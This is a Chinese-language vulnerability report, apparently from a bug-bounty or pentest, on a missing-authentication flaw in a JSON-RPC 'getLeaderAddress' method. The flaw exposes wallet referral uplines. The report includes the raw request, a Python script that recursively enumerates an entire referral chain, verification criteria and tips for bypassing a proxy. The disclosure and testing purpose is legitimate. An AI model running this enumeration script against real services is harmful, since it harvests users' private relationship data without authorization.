# JSON-RPC getLeaderAddress 零鉴权 → 推荐关系链任意枚举

## 结论
`POST /pledge/rpc/api` 的 JSON-RPC 方法 `getLeaderAddress` 不做任何鉴权：
不带 Token / Address / Cookie，仅凭 params 中的钱包地址即可读到其推荐上级地址。
返回值可直接作为下一次输入，逐级向上递归，零凭证还原任意钱包的完整推荐关系链。

## 前置
- 目标 JSON-RPC 端点可达（Cloudflare 前置亦可）
- 无需账号、Token、Address 头、Cookie
- 直连源站，`--noproxy '*'`

## 复现
1) 单次查询
```
POST /pledge/rpc/api HTTP/2
Host: <HOST>
Content-Type: application/json-rpc

{"id":"1","jsonrpc":"2.0","method":"getLeaderAddress","params":["0x<ADDR>"]}
```
→ `{"jsonrpc":"2.0","id":"1","result":"0x<UPLINE>"}`

2) 递归枚举整条链
```python
import requests
url, cur, chain = "https://<HOST>/pledge/rpc/api", "0x<START>", []
for _ in range(50):
    r = requests.post(url, json={"id":"1","jsonrpc":"2.0",
                                 "method":"getLeaderAddress","params":[cur]},
                      headers={"Content-Type":"application/json-rpc"}, timeout=10).json()
    nxt = r.get("result") or ""
    if not nxt or nxt.lower() == cur.lower():
        break
    chain.append((cur, nxt))
    cur = nxt
print(chain)   # (下级, 直接上级) 逐跳
```

3) 负控
```
{"id":"1","jsonrpc":"2.0","method":"getLeaderAddress","params":["0x1111111111111111111111111111111111111111"]}
```
→ `{"jsonrpc":"2.0","id":"1","result":""}`

## 判据
| 观察 | 结论 |
|---|---|
| 无任何认证头，200 且 result 为非空地址 | 未授权读取成立 |
| 返回地址作为下一次 params 继续返回非空 | 可递归枚举完整关系链 |
| 随机地址返回空串 | 排除固定回显/缓存，真实查库 |
| 同主机其它方法无 token → 500 `{"code":-32001,"message":"token invalid or expired"}` | 单方法鉴权缺口，不是整站无鉴权 |
| 同一后端镜像域无凭证返回同样结果 | 站群共用后端，修复需同步 |

## 失败常见原因
- 走本机代理 → 代理页/TLS 重置（假阴性）：加 `--noproxy '*'`
- 返回 `-32001 token invalid or expired` → 已加鉴权（修复）
- 地址未归一化为 0x + 40 位小写十六进制 → 空串/报错
- 到达根节点后返回空串是正常终止，不是失败